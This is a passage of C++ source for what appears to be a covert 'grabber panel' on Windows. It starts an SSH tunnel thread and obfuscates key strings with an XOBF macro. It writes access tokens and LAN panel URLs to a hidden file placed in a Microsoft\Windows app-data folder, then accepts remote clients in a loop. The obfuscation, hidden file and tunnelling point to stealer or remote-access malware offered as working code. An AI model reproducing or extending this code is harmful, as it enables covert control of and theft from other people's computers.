        std::thread(ssh_tunnel_worker, parsed_port).detach();
    }

    const std::string token = load_or_create_token();
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    const std::wstring computer = [] {
        wchar_t name[256] = {};
        DWORD size = std::size(name);
        return GetComputerNameW(name, &size)
            ? std::wstring(name, size)
            : std::wstring(L"localhost");
    }();
    std::string access =
        "bind=" + narrow_utf8(bind_w) + "\r\n" +
        "port=" + narrow_utf8(port_w) + "\r\n" +
        XOBF("token=")+ token + "\r\n" +
        "local_url=http://127.0.0.1:" + narrow_utf8(port_w) +
        XOBF("/?token=")+ token + "\r\n" +
        "lan_url=http://" + narrow_utf8(computer) + ":" +
        narrow_utf8(port_w) + XOBF("/?token=")+ token + "\r\n";
    write_utf8_file(
        join_path(join_path(local, L"Microsoft\\Windows"),
                  L"PanelAccess.txt"),
        access);
    SetFileAttributesW(
        join_path(join_path(local, L"Microsoft\\Windows"),
                  L"PanelAccess.txt").c_str(),
        FILE_ATTRIBUTE_HIDDEN);

    const std::wstring test_seconds =
        env_string(L"GRABBER_PANEL_TEST_SECONDS", L"0");
    const unsigned long auto_exit_seconds =
        std::strtoul(narrow_utf8(test_seconds).c_str(), nullptr, 10);
    if (auto_exit_seconds > 0) {
        std::thread([auto_exit_seconds] {
            Sleep(static_cast<DWORD>(auto_exit_seconds * 1000));
            ExitProcess(0);
        }).detach();
    }

    for (;;) {
        SOCKET client = accept(listener, nullptr, nullptr);
        if (client == INVALID_SOCKET) continue;
        std::thread(handle_client, client, token).detach();
    }
}
